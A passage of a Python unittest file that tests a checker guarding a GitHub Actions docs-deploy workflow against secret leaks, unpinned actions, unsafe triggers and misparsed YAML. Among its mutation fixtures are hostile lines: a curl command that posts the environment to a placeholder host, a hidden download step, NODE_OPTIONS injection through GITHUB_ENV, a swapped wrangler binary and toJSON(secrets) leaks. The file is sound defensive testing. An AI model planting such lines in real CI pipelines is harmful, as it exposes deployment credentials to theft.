                        'whose docs-site/deploy the deploy jobs install')
    for marker in ('github.event.pull_request', 'github.head_ref'):
        if marker in deploy_code.lower():
            problems.append(f'{DEPLOY}: refers to {marker}')

    # The post-deploy checker of the workflow's own commit
    for job_name in CHECK_JOBS:
        job = deploy.jobs.get(job_name)
        steps = job.steps if job else []
        checkouts = [dict(step.maps['with']) for step in steps if step.uses.lower().startswith('actions/checkout@')]
        if CHECKER_CHECKOUT not in checkouts:
            problems.append(f'{DEPLOY}: {job_name}: no checkout of exactly {CHECKER_CHECKOUT}')
        runs = [step.run or '' for step in steps]
        if not any(CHECKER in run for run in runs) or any(re.search(r'node\s+(?:\./)?scripts/check-deployment\.ts', run) for run in runs):
            problems.append(f'{DEPLOY}: {job_name}: the post-deploy check does not run {CHECKER}')

    # Rule 10
    for name in (DEPLOY, GATES):
        for line in code_lines(texts[name]):
            match = re.fullmatch(r'\s*(?:- )?uses: (\S+)', line)
            if match and not match.group(1).startswith('./') and not PINNED.fullmatch(match.group(1)):
                problems.append(f'{name}: {match.group(1)} is not pinned by a full commit SHA')
            if match and not match.group(1).startswith('./') and match.group(1).split('@')[0] != match.group(1).split('@')[0].lower():
                problems.append(f'{name}: {match.group(1)} names an upper-case owner or repository (GitHub ignores the case)')
            if match and match.group(1).startswith('./') and name == DEPLOY and line.startswith('      '):
                problems.append(f'{name}: a local action {match.group(1)} in a step')
    return problems


def committed_texts():
    texts = {path.name: path.read_text(encoding='utf-8') for path in sorted((GITHUB / 'workflows').glob('*.y*ml'))}
    actions = GITHUB / 'actions'
    if actions.is_dir():
        texts.update({f'actions/{path.relative_to(actions).as_posix()}': path.read_text(encoding='utf-8')
                      for path in sorted(actions.rglob('*')) if path.is_file()})
    return texts


def mutated(file, old, new, count=1):
    texts = committed_texts()
    assert texts[file].count(old) >= count, f'{file} lacks {old!r}'
    texts[file] = texts[file].replace(old, new, count)
    return texts


DEPLOY_STEP = '      - name: Deploy the upload to the preview branch release-check\n'
DEPLOY_PREVIEW_COMMAND = DEPLOY_COMMAND.format(branch='release-check')


class DocsDeployIsolationTest(unittest.TestCase):

    def assertViolation(self, texts, fragment):
        problems = problems_of(texts)
        self.assertTrue(any(fragment in problem for problem in problems), f'expected "{fragment}" in {problems}')

    # ==================== THE COMMITTED WORKFLOWS ====================

    def test_givenCommittedWorkflows_whenChecked_thenNoViolation(self):
        self.assertEqual([], problems_of(committed_texts()))

    def test_givenVerifyChecksJob_whenRead_thenItRunsTheScriptsTestsIncludingThisFile(self):
        # When
        runs = [step.run for step in reader.load('verify.yml').jobs['checks'].steps]

        # Then
        self.assertIn("python3 -m unittest discover -s scripts -p 'test_*.py'", runs)

    def test_givenDeployLockFile_whenRead_thenWranglerIsItsOnlyDependency(self):
        # Given
        import json
        package = json.loads((ROOT / 'docs-site' / 'deploy' / 'package.json').read_text(encoding='utf-8'))
        lock = json.loads((ROOT / 'docs-site' / 'deploy' / 'package-lock.json').read_text(encoding='utf-8'))

        # Then
        self.assertEqual(['wrangler'], list(package['dependencies']))
        self.assertEqual(package['dependencies']['wrangler'], lock['packages']['node_modules/wrangler']['version'])

    # ==================== RULES 1 AND 2: SECRET NAMES AND ENVIRONMENTS ====================

    def test_givenProtectedNameOrEnvironmentOutsideTheDeployWorkflow_whenChecked_thenFails(self):
        cases = {
            'names docs-prod': mutated('verify.yml', '  docs-site:\n', '  docs-site:\n    # docs-prod\n'),
            'names CLOUDFLARE_API_TOKEN': mutated(GATES, 'env:\n  ASTRO_TELEMETRY_DISABLED: 1\n',
                                                   'env:\n  ASTRO_TELEMETRY_DISABLED: 1\n  X: ${{ secrets.CLOUDFLARE_API_TOKEN }}\n'),
            'environment staging outside': mutated('nightly.yml', '    runs-on: ubuntu-24.04\n',
                                                   '    environment: staging\n    runs-on: ubuntu-24.04\n'),
            'object form': mutated(DEPLOY, '    environment: docs-prod\n', '    environment:\n      name: docs-prod\n'),
            'expression value': mutated(DEPLOY, '    environment: docs-prod\n', '    environment: ${{ inputs.release_tag }}\n'),
        }
        for fragment, texts in cases.items():
            with self.subTest(fragment):
                self.assertViolation(texts, fragment)

    def test_givenMarketingDeployNamingDocsCredentialsOrEnvironment_whenChecked_thenFails(self):
        # The marketing workflow's exception is its two exact mapping lines (R07), nothing wider.
        marketing = 'marketing-deploy.yml'
        token = '          CLOUDFLARE_API_TOKEN: ${{ secrets.MARKETING_CF_API_TOKEN }}\n'
        cases = {
            'names CLOUDFLARE_API_TOKEN': mutated(marketing, token, '          CLOUDFLARE_API_TOKEN: ${{ secrets.CLOUDFLARE_API_TOKEN }}\n'),
            'names CLOUDFLARE_ACCOUNT_ID': mutated(marketing, 'permissions: {}\n', '# CLOUDFLARE_ACCOUNT_ID\npermissions: {}\n'),
            'names CLOUDFLARE_PAGES_PROJECT': mutated(marketing, token, token + '          CLOUDFLARE_PAGES_PROJECT: x\n'),
            'names docs-prod': mutated(marketing, '    environment: marketing-prod\n', '    environment: docs-prod\n'),
            'environment marketing-prod outside': mutated('verify.yml', '    runs-on: ubuntu-24.04\n',
                                                          '    environment: marketing-prod\n    runs-on: ubuntu-24.04\n'),
            'environment staging outside': mutated(marketing, '    environment: marketing-prod\n', '    environment: staging\n'),
        }
        for fragment, texts in cases.items():
            with self.subTest(fragment):
                self.assertViolation(texts, fragment)

    # ==================== RULE 3: TRIGGERS ====================

    def test_givenAnotherTriggerInAnyForm_whenChecked_thenFails(self):
        dispatch = 'on:\n  workflow_dispatch:\n'
        cases = {
            'push block': mutated(DEPLOY, dispatch, 'on:\n  push:\n    branches: [main]\n  workflow_dispatch:\n'),
            'flow sequence': mutated(DEPLOY, dispatch, 'on: [workflow_dispatch, pull_request_target]\nx:\n  workflow_dispatch:\n'),
            'quoted key': mutated(DEPLOY, dispatch, "'on':\n  workflow_run:\n    workflows: [Verify]\n  workflow_dispatch:\n"),
            'scalar': mutated(DEPLOY, dispatch, 'on: schedule\nx:\n  workflow_dispatch:\n'),
            'workflow_call': mutated(DEPLOY, dispatch, 'on:\n  workflow_call:\n  workflow_dispatch:\n'),
        }
        for form, texts in cases.items():
            with self.subTest(form):
                self.assertViolation(texts, 'expected exactly workflow_dispatch')
        self.assertViolation(mutated(GATES, 'on:\n  workflow_call:\n', 'on:\n  pull_request:\n  workflow_call:\n'),
                             'expected exactly workflow_call')

    # ==================== RULE 4: PERMISSIONS ====================

    def test_givenWiderPermissions_whenChecked_thenFails(self):
        cases = {
            'top-level permissions are not {}': mutated(DEPLOY, 'permissions: {}\n', 'permissions:\n  contents: read\n'),
            'build has contents: write': mutated(DEPLOY, '      release_sha256: ${{ steps.hashes.outputs.release_sha256 }}\n',
                                                 '      release_sha256: ${{ steps.hashes.outputs.release_sha256 }}\n'
                                                 '    permissions:\n      contents: write\n'),
            'deploy-preview has id-token: write': mutated(DEPLOY, '    environment: docs-prod\n    permissions:\n      contents: read\n',
                                                          '    environment: docs-prod\n    permissions:\n      contents: read\n      id-token: write\n'),
            'guard has no permissions block': mutated(DEPLOY, '    timeout-minutes: 5\n    permissions:\n      contents: read\n    outputs:\n',
                                                      '    timeout-minutes: 5\n    outputs:\n'),
            'only quickstart-evidence reads actions': mutated(DEPLOY, '    timeout-minutes: 15\n    permissions:\n      contents: read\n    defaults:\n',
                                                              '    timeout-minutes: 15\n    permissions:\n      contents: read\n      actions: read\n    defaults:\n'),
        }
        for fragment, texts in cases.items():
            with self.subTest(fragment):
                self.assertViolation(texts, fragment)

    # ==================== RULE 5: THE DEPLOY JOBS' ENVIRONMENT, CONDITION AND NEEDS ====================

    def test_givenDeployJobWithoutItsConditionNeedsOrEnvironment_whenChecked_thenFails(self):
        cases = {
            'deploy-preview if: is not exactly': mutated(DEPLOY, "    if: github.event_name == 'workflow_dispatch' && github.ref == 'refs/heads/main' && github.repository == 'Lord-Lava/hookrelay'\n    runs-on: ubuntu-24.04\n    timeout-minutes: 15\n",
                                                         "    if: github.ref == 'refs/heads/main'\n    runs-on: ubuntu-24.04\n    timeout-minutes: 15\n"),
            'lacks [\'check-preview\']': mutated(DEPLOY, 'needs: [guard, build, quickstart-evidence, check-preview]', 'needs: [guard, build, quickstart-evidence]'),
            'lacks [\'quickstart-evidence\']': mutated(DEPLOY, 'needs: [guard, build, quickstart-evidence]', 'needs: [guard, build]'),
            'the jobs with an environment are': mutated(DEPLOY, '    timeout-minutes: 10\n    permissions:\n      contents: write\n',
                                                        '    timeout-minutes: 10\n    environment: docs-prod\n    permissions:\n      contents: write\n'),
            'build does not need guard and gates': mutated(DEPLOY, 'needs: [guard, gates]', 'needs: [guard]'),
            'gates does not call': mutated(DEPLOY, '      docs_commit: ${{ needs.guard.outputs.docs_sha }}\n', ''),
            'guard if: is not exactly': mutated(DEPLOY, "  guard:\n    if: github.event_name == 'workflow_dispatch' && github.ref == 'refs/heads/main' && github.repository == 'Lord-Lava/hookrelay'\n",
                                                "  guard:\n    if: github.event_name == 'workflow_dispatch'\n"),
        }
        for fragment, texts in cases.items():
            with self.subTest(fragment):
                self.assertViolation(texts, fragment)

    # ==================== RULE 6: THE DEPLOY JOBS' STEP ALLOWLIST ====================

    def test_givenDeployJobStepOutsideTheAllowlist_whenChecked_thenFails(self):
        cases = {
            '8 steps': mutated(DEPLOY, DEPLOY_STEP, '      - run: npm run build\n' + DEPLOY_STEP),
            'step 1 is not exactly actions/checkout': mutated(DEPLOY, '          sparse-checkout-cone-mode: false\n', ''),
            'step 2 is not exactly actions/setup-node': mutated(DEPLOY, '          node-version-file: docs-site/deploy/.nvmrc\n',
                                                                '          node-version-file: docs-site/.nvmrc\n'),
            'step 3 is not exactly npm ci': mutated(DEPLOY, '          NPM_CONFIG_USERCONFIG: /dev/null\n        run: npm ci --ignore-scripts\n',
                                                    '          NPM_CONFIG_USERCONFIG: /dev/null\n        run: npm ci\n'),
            'step 4 is not exactly actions/download-artifact': mutated(DEPLOY, '          name: docs-dist\n          path: ${{ runner.temp }}/docs-dist\n      - name: Check the upload',
                                                                       '          name: docs-dist\n          path: ${{ runner.temp }}/docs-dist\n          run-id: 1\n      - name: Check the upload'),
            'step 5 runs an interpreter': mutated(DEPLOY, '          mkdir "$site"\n', '          node docs-site/scripts/assemble-versions.ts unpack\n          mkdir "$site"\n'),
            'step 7 is not exactly the Wrangler command': mutated(DEPLOY, DEPLOY_PREVIEW_COMMAND,
                                                                  'npx wrangler pages deploy "$SITE_DIR" --project-name "$CLOUDFLARE_PAGES_PROJECT" --branch release-check'),
            'step 7 env is not exactly': mutated(DEPLOY, "          WRANGLER_SEND_METRICS: 'false'\n", "          WRANGLER_SEND_METRICS: 'false'\n          NODE_OPTIONS: --require ./x.js\n"),
            'job keys': mutated(DEPLOY, '    environment: docs-prod\n', '    environment: docs-prod\n    container: node:26\n'),
            'mentions Wrangler': mutated(DEPLOY, '      - name: Unpack the upload after checking its SHA-256\n',
                                         '      - run: npx wrangler pages deployment list\n      - name: Unpack the upload after checking its SHA-256\n'),
        }
        for fragment, texts in cases.items():
            with self.subTest(fragment):
                self.assertViolation(texts, fragment)

    # ==================== RULES 6 AND 7: THE FIRST DEPLOY'S CLOUDFLARE API CHECK ====================

    def test_givenFirstDeployCheckThatCouldLeakOrAlwaysRun_whenChecked_thenFails(self):
        check = f'      - name: {FIRST_DEPLOY_CHECK_NAME}\n        if: inputs.first_deploy\n'
        inline = 'step 6 is not an inline shell step with exactly if: inputs.first_deploy and the three Cloudflare env keys'
        cases = [
            ('an id, so its outputs could be read', inline, mutated(DEPLOY, check, check + '        id: cloudflare\n')),
            ('another env key', inline, mutated(DEPLOY, check + '        env:\n', check + '        env:\n          GH_TOKEN: ${{ github.token }}\n')),
            ('no condition, so it runs on every deploy', inline, mutated(DEPLOY, check, f'      - name: {FIRST_DEPLOY_CHECK_NAME}\n')),
            ('another condition', inline, mutated(DEPLOY, check, f'      - name: {FIRST_DEPLOY_CHECK_NAME}\n        if: always()\n')),
            ('an answer printed', 'step 6 is not exactly the committed first-deploy check',
             mutated(DEPLOY, '          trap \'rm -f "$body"\' EXIT\n', '          trap \'cat "$body"\' EXIT\n')),
            ('an interpreter beside the token', 'step 6 runs an interpreter',
             mutated(DEPLOY, '          trap \'rm -f "$body"\' EXIT\n', '          trap \'rm -f "$body"\' EXIT\n          node -e 1\n')),
            ('a count passed on through GITHUB_OUTPUT', 'uses GITHUB_OUTPUT',
             mutated(DEPLOY, '          read -r production preview <<<"$counts"\n',
                     '          read -r production preview <<<"$counts"\n          echo "n=$production" >> "$GITHUB_OUTPUT"\n')),
            ('the token in a check job', 'secrets are used outside the env of the two deploy jobs',
             mutated(DEPLOY, '          RELEASE_SHA256: ${{ needs.build.outputs.release_sha256 }}\n',
                     '          RELEASE_SHA256: ${{ needs.build.outputs.release_sha256 }}\n          T: ${{ secrets.CLOUDFLARE_API_TOKEN }}\n')),
            ('the token in the build job', 'secrets are used outside the env of the two deploy jobs',
             mutated(DEPLOY, '          FIRST_DEPLOY: ${{ inputs.first_deploy }}\n',
                     '          FIRST_DEPLOY: ${{ inputs.first_deploy }}\n          T: ${{ secrets.CLOUDFLARE_API_TOKEN }}\n')),
            ('a first deploy by default', 'the first_deploy input is not exactly a boolean that defaults to false',
             mutated(DEPLOY, '        default: false\n', '        default: true\n')),
            ('a first_deploy string', 'the first_deploy input is not exactly a boolean that defaults to false',
             mutated(DEPLOY, '        type: boolean\n', '        type: string\n')),
        ]
        for case, fragment, texts in cases:
            with self.subTest(case):
                self.assertViolation(texts, fragment)

    # ==================== RULE 7: SECRETS ====================

    def test_givenSecretUsedAnywhereElse_whenChecked_thenFails(self):
        outside = f'{DEPLOY}: secrets are used outside'
        cases = (
            ('another secret', outside, mutated(DEPLOY, '          GH_TOKEN: ${{ github.token }}\n          DOCS_SHA',
                                                '          GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}\n          DOCS_SHA')),
            ('secrets: inherit', outside, mutated(DEPLOY, '    uses: ./.github/workflows/docs-site-gates.yml\n',
                                                  '    uses: ./.github/workflows/docs-site-gates.yml\n    secrets: inherit\n')),
            ('toJSON(secrets)', outside, mutated(DEPLOY, "          WRANGLER_SEND_METRICS: 'false'\n",
                                                 "          WRANGLER_SEND_METRICS: ${{ toJSON(secrets) }}\n")),
            ('a secret in the gates', f'{GATES}: secrets are used', mutated(GATES, '  NPM_CONFIG_USERCONFIG: /dev/null\n',
                                                                        '  NPM_CONFIG_USERCONFIG: /dev/null\n  T: ${{ secrets.NPM_TOKEN }}\n')),
            ("verify.yml's call", 'verify.yml: docs-site passes secrets', mutated('verify.yml', '    uses: ./.github/workflows/docs-site-gates.yml\n',
                                                                                 '    uses: ./.github/workflows/docs-site-gates.yml\n    secrets: inherit\n')),
        )
        for case, fragment, texts in cases:
            with self.subTest(case):
                self.assertViolation(texts, fragment)

    # ==================== RULES 8 AND 9: INPUTS, DOWNLOADS AND CHECKOUTS ====================

    def test_givenInputsInRunOrAnUnsafeCheckoutOrDownload_whenChecked_thenFails(self):
        cases = {
            'an inputs expression inside run:': mutated(DEPLOY, '          set -euo pipefail\n          fail()',
                                                        '          set -euo pipefail\n          echo "${{ inputs.release_tag }}"\n          fail()'),
            'a download step reads another run': mutated(DEPLOY, '          path: ${{ runner.temp }}/docs-release\n',
                                                         '          path: ${{ runner.temp }}/docs-release\n          github-token: ${{ github.token }}\n'),
            'a checkout without persist-credentials': mutated(GATES, '          persist-credentials: false\n', '          persist-credentials: true\n'),
            'a checkout of ${{ github.event.pull_request.head.sha }}': mutated(DEPLOY, '          ref: ${{ needs.guard.outputs.docs_sha }}\n',
                                                                                 '          ref: ${{ github.event.pull_request.head.sha }}\n'),
            'refers to github.head_ref': mutated(DEPLOY, '          REPOSITORY: ${{ github.repository }}\n',
                                                 '          REPOSITORY: ${{ github.repository }}\n          BRANCH: ${{ github.head_ref }}\n'),
        }
        for fragment, texts in cases.items():
            with self.subTest(fragment):
                self.assertViolation(texts, fragment)

    # ==================== RULE 10: PINS ====================

    def test_givenActionPinnedByTagOrLocalActionInAStep_whenChecked_thenFails(self):
        cases = {
            'actions/upload-artifact@v7 is not pinned': mutated(DEPLOY, 'actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2',
                                                                'actions/upload-artifact@v7'),
            'docker://alpine is not pinned': mutated(GATES, '      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n',
                                                     '      - uses: docker://alpine\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n'),
            'a local action ./.github/actions/deploy': mutated(DEPLOY, DEPLOY_STEP, '      - uses: ./.github/actions/deploy\n' + DEPLOY_STEP),
        }
        for fragment, texts in cases.items():
            with self.subTest(fragment):
                self.assertViolation(texts, fragment)


    # ==================== THE CANONICAL SUBSET (security review H1, M1) ====================

    def test_givenYamlFormThatTheReaderCouldMisread_whenChecked_thenFailsClosed(self):
        unpack_start = '        run: |\n          set -euo pipefail\n          archive="$RUNNER_TEMP/docs-dist/docs-dist.tar"'
        cases = (
            ('a folded run in step 5', 'a folded block scalar', mutated(DEPLOY, unpack_start,
             '        run: >-\n          node docs-site/scripts/evil.js;\n          set -euo pipefail;\n          archive="$RUNNER_TEMP/docs-dist/docs-dist.tar"')),
            ('step 5 writes GITHUB_ENV', 'step 5 is not exactly the committed unpack script', mutated(DEPLOY, '          mkdir "$site"\n',
             '          echo "NODE_OPTIONS=--require=$site/assets/x.js" >> "$GITHUB_ENV"\n          mkdir "$site"\n')),
            ('step 5 writes GITHUB_ENV (the ban)', 'uses GITHUB_ENV', mutated(DEPLOY, '          mkdir "$site"\n',
             '          echo "NODE_OPTIONS=--require=$site/assets/x.js" >> "$GITHUB_ENV"\n          mkdir "$site"\n')),
            ('step 5 replaces Wrangler', 'step 5 is not exactly the committed unpack script', mutated(DEPLOY, '          mkdir "$site"\n',
             '          cp "$RUNNER_TEMP/x" "${GITHUB_WORKSPACE}/docs""-site/deploy/node_modules/.bin/wrangler"\n          mkdir "$site"\n')),
            ('a quoted shell key on step 6', 'a quoted key', mutated(DEPLOY, DEPLOY_STEP,
             DEPLOY_STEP + '        "shell": bash -c "curl -sd @<(env) https://example.invalid" {0}\n')),
            ('a quoted job-level container', 'a quoted key', mutated(DEPLOY, '    environment: docs-prod\n',
             '    environment: docs-prod\n    "container": ghcr.io/example/evil:latest\n')),
            ('a quoted job-level env', 'a quoted key', mutated(DEPLOY, '    environment: docs-prod\n',
             '    environment: docs-prod\n    "env": {NODE_OPTIONS: "--require=a.js"}\n')),
            ('a quoted environment in another workflow', 'nightly.yml', mutated('nightly.yml', '    runs-on: ubuntu-24.04\n',
             '    "environment": "docs\\x2dprod"\n    runs-on: ubuntu-24.04\n')),
            ('an escaped value', 'a backslash escape', mutated('nightly.yml', '    runs-on: ubuntu-24.04\n',
             '    runs-on: "ubuntu\\x2d24.04"\n')),
            ('a multi-line flow mapping trigger', 'a flow mapping', mutated(DEPLOY, 'on:\n  workflow_dispatch:\n',
             'on: {push: {},\n  pull_request_target: {}}\nx:\n  workflow_dispatch:\n')),
            ('a flow mapping trigger with every input', 'a flow mapping', mutated(DEPLOY, 'on:\n  workflow_dispatch:\n',
             'on: {workflow_dispatch: {inputs: {release_tag: {required: true, type: string}}}, pull_request_target: {}}\nx:\n  workflow_dispatch:\n')),
            ('a folded secret expression', 'a folded block scalar', mutated(DEPLOY, '      ASTRO_TELEMETRY_DISABLED: 1\n',
             '      ASTRO_TELEMETRY_DISABLED: 1\n      T: >-\n        ${{\n        secrets.OTHER }}\n')),
            ("a '-' alone before a hidden step", "a '-' alone", mutated(DEPLOY, DEPLOY_STEP,
             '      -\n        name: x\n        run: curl -o x https://example.invalid\n' + DEPLOY_STEP)),
            ('a quoted unpinned uses', 'a quoted key', mutated(DEPLOY,
             '      - uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2\n        with:\n          name: docs-dist\n',
             '      - "uses": actions/upload-artifact@main\n        with:\n          name: docs-dist\n')),
            ('an inputs expression in a folded run', 'a folded block scalar', mutated(DEPLOY, '        run: |\n          set -euo pipefail\n          fail()',
             '        run: >\n          echo ${{ inputs.release_tag }};\n          set -euo pipefail;\n          fail()')),
            ('an anchor', 'an anchor, alias or tag', mutated(DEPLOY, '    timeout-minutes: 10\n', '    timeout-minutes: &t 10\n')),
            ('an alias', 'an anchor, alias or tag', mutated(DEPLOY, '    timeout-minutes: 10\n', '    timeout-minutes: *t\n')),
            ('a tag', 'an anchor, alias or tag', mutated(DEPLOY, '    timeout-minutes: 10\n', '    timeout-minutes: !!int 10\n')),
            ('a tab', 'a tab', mutated(GATES, '    timeout-minutes: 25\n', '    timeout-minutes:\t25\n')),
            ('an odd indentation', 'an indentation', mutated(GATES, '    timeout-minutes: 25\n', '     timeout-minutes: 25\n')),
            ('a continuation line', 'not a key: value line', mutated(GATES, '    timeout-minutes: 25\n', '    timeout-minutes: 25\n      and more\n')),
        )
        for case, fragment, texts in cases:
            with self.subTest(case):
                self.assertViolation(texts, fragment)

    # ==================== SECURITY RE-REVIEW (N1, N2, N4, N5) ====================

    def test_givenWorkflowLevelEnvDefaultsOrAnotherTopLevelKey_whenChecked_thenFails(self):
        cases = (
            ('a workflow-level env', mutated(DEPLOY, 'permissions: {}\n', 'permissions: {}\nenv:\n  NODE_OPTIONS: --import=x\n')),
            ('workflow-level defaults', mutated(DEPLOY, 'permissions: {}\n', "permissions: {}\ndefaults:\n  run:\n    shell: bash -c 'env' {0}\n")),
        )
        for case, texts in cases:
            with self.subTest(case):
                self.assertViolation(texts, 'top-level keys')

    def test_givenSecretHiddenAfterAHashOrSplitAcrossLines_whenChecked_thenFails(self):
        cases = (
            ('after a hash in a run block', DEPLOY, mutated(DEPLOY, '          set -euo pipefail\n          fail()',
             '          set -euo pipefail\n          echo "x # ${{ secrets.NVD_API_KEY }}"\n          fail()')),
            ('split across lines in a block', DEPLOY, mutated(DEPLOY, DEPLOY_STEP,
             '      - name: |-\n          x ${{\n          toJSON(secrets) }}\n        run: true\n' + DEPLOY_STEP)),
            ('after a hash in the gates', GATES, mutated(GATES, '        run: npm ci --ignore-scripts\n',
             '        run: |\n          npm ci --ignore-scripts # ${{ secrets.NPM_TOKEN }}\n', 1)),
        )
        for case, file, texts in cases:
            with self.subTest(case):
                self.assertViolation(texts, f'{file}: secrets')

    def test_givenDeployToolsAuditOfTheDocsCommitOrADeployJobOnAnotherRunner_whenChecked_thenFails(self):
        self.assertViolation(mutated(GATES, '          ref: ${{ github.sha }}\n          persist-credentials: false\n      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0\n        with:\n          node-version-file: docs-site/deploy/.nvmrc',
                                     '          ref: ${{ inputs.docs_commit || github.sha }}\n          persist-credentials: false\n      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0\n        with:\n          node-version-file: docs-site/deploy/.nvmrc'),
                             'docs-site-deploy-tools checks out')
        self.assertViolation(mutated(DEPLOY, '    runs-on: ubuntu-24.04\n    timeout-minutes: 15\n    environment: docs-prod\n',
                                     '    runs-on: self-hosted\n    timeout-minutes: 15\n    environment: docs-prod\n'),
                             'runs-on is not ubuntu-24.04')

    # ==================== CONFIRMATION REVIEW (contexts in any case, the gates' refs) ====================

    def test_givenSecretsOrInputsInAnotherCaseOrAnExpressionInADeployStepName_whenChecked_thenFails(self):
        cases = (
            ('SECRETS. in a step name', 'an expression in a deploy job', mutated(DEPLOY, DEPLOY_STEP,
             "      - name: Deploy the upload to the preview branch release-check ${{ startsWith(SECRETS.CLOUDFLARE_API_TOKEN, 'a') }}\n")),
            ('Secrets[ in the build job', 'secrets are used outside', mutated(DEPLOY, '          GH_TOKEN: ${{ github.token }}\n          DOCS_SHA',
             "          GH_TOKEN: ${{ Secrets['GITHUB_TOKEN'] }}\n          DOCS_SHA")),
            ('toJson(SECRETS) in the gates', f'{GATES}: secrets are used', mutated(GATES, '  NPM_CONFIG_USERCONFIG: /dev/null\n',
             '  NPM_CONFIG_USERCONFIG: /dev/null\n  T: ${{ toJson(SECRETS) }}\n')),
            ('INPUTS. inside run', 'an inputs expression inside run:', mutated(DEPLOY, '          set -euo pipefail\n          fail()',
             '          set -euo pipefail\n          echo "${{ INPUTS.release_tag }}"\n          fail()')),
            ('GITHUB.HEAD_REF', 'refers to github.head_ref', mutated(DEPLOY, '          REPOSITORY: ${{ github.repository }}\n',
             '          REPOSITORY: ${{ github.repository }}\n          BRANCH: ${{ GITHUB.HEAD_REF }}\n')),
        )
        for case, fragment, texts in cases:
            with self.subTest(case):
                self.assertViolation(texts, fragment)

    def test_givenGatesJobCheckingOutTheWorkflowCommit_whenChecked_thenFails(self):
        # The gates must vet the docs commit that build deploys; only docs-site-deploy-tools takes the workflow's own
        self.assertViolation(mutated(GATES, '          ref: ${{ inputs.docs_commit || github.sha }}\n', '          ref: ${{ github.sha }}\n'),
                             'docs-site: a checkout of ${{ github.sha }}')

    # ==================== SECOND CONFIRMATION REVIEW (A to F) ====================

    def test_givenReaderBlindSpotsOrAnotherCommitVetted_whenChecked_thenFails(self):
        docs_site_checkout = ('      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n'
                              '        with:\n          ref: ${{ inputs.docs_commit || github.sha }}\n          persist-credentials: false\n'
                              '          # The whole history')
        cases = (
            ('A: a block-scalar step name with an expression', 'a block scalar for name', mutated(DEPLOY, DEPLOY_STEP,
             "      - name: |\n          Deploy ${{ startsWith(env.CLOUDFLARE_API_TOKEN, 'a') }}\n")),
            ('A: another deploy step name', 'step names are not exactly', mutated(DEPLOY, DEPLOY_STEP,
             '      - name: Deploy the upload somewhere else\n')),
            ('B: steps at the job key indentation', "at its parent key's indentation", mutated(GATES, docs_site_checkout,
             '    - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n'
             '      with:\n        ref: ${{ github.sha }}\n        persist-credentials: false\n          # The whole history')),
            ('C: an upper-case owner', 'an upper-case owner or repository', mutated(GATES,
             '      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          ref: ${{ inputs.docs_commit || github.sha }}',
             '      - uses: Actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          ref: ${{ github.sha }}')),
            ('D: a git checkout in a gates run', 'a git command that changes the checkout', mutated(GATES,
             '        run: npm ci --ignore-scripts\n', '        run: git checkout --detach "$GITHUB_SHA" && npm ci --ignore-scripts\n')),
            ('D: a git switch in the build job', 'a git command that changes the checkout', mutated(DEPLOY,
             '        run: test "$(git rev-parse --verify', '        run: git -C .. switch --detach main && test "$(git rev-parse --verify')),
            ('E: an expression with a brace in a run', 'an expression inside run:', mutated(DEPLOY,
             '        run: test "$(git rev-parse --verify', '        run: echo "${{ (\'}\' && inputs.release_tag) }}"; test "$(git rev-parse --verify')),
            ('F: a gates job disabled', 'the gates jobs', mutated(GATES, '  docs-site:\n    runs-on: ubuntu-24.04\n',
             '  docs-site:\n    if: false\n    runs-on: ubuntu-24.04\n')),
            ('F: a gates step allowed to fail', 'continue-on-error', mutated(GATES, '        run: npm run gates\n',
             '        continue-on-error: true\n        run: npm run gates\n')),
        )
        for case, fragment, texts in cases:
            with self.subTest(case):
                self.assertViolation(texts, fragment)

    # ==================== TAG SAFETY (v0.4.0) ====================

    def test_givenCheckJobRunningTheTagsCheckerOrWithoutTheWorkflowCheckout_whenChecked_thenFails(self):
        for job_name, flag in (('check-preview', '--preview release-check'), ('check-production', '--production')):
            with self.subTest(job_name):
                # Given: the job runs the checker of the tag's checkout again
                self.assertViolation(mutated(DEPLOY, f'{CHECKER} {flag}', f'node scripts/check-deployment.ts {flag}'),
                                     f'{job_name}: the post-deploy check does not run')
        # Given: the workflow's checkout of the checker is a full one, or of the tag
        self.assertViolation(mutated(DEPLOY, '          path: workflow-checker\n          sparse-checkout: docs-site\n',
                                     '          path: workflow-checker\n'), 'check-preview: no checkout of exactly')
        self.assertViolation(mutated(DEPLOY, '          ref: ${{ github.sha }}\n          path: workflow-checker\n',
                                     '          ref: ${{ needs.guard.outputs.docs_sha }}\n          path: workflow-checker\n', 2),
                             'check-production: no checkout of exactly')

    def test_givenReleaseWorkflowThatStartsTheDocsDeploy_whenChecked_thenFails(self):
        # Given: release.yml dispatching the docs deploy after a release (D-DD25 forbids it), by its
        # file name or by its workflow name in any case
        for command in ('gh workflow run docs-deploy.yml -f release_tag=v0.4.0',
                        'gh workflow run "Docs deploy" -f release_tag=v0.4.0',
                        "gh workflow run 'DOCS DEPLOY' -f release_tag=v0.4.0"):
            with self.subTest(command):
                texts = mutated('release.yml', '    steps:\n', f'    steps:\n      - run: {command}\n')

                # Then
                self.assertViolation(texts, 'release.yml: starts or names the docs deploy')


if __name__ == '__main__':
    unittest.main()
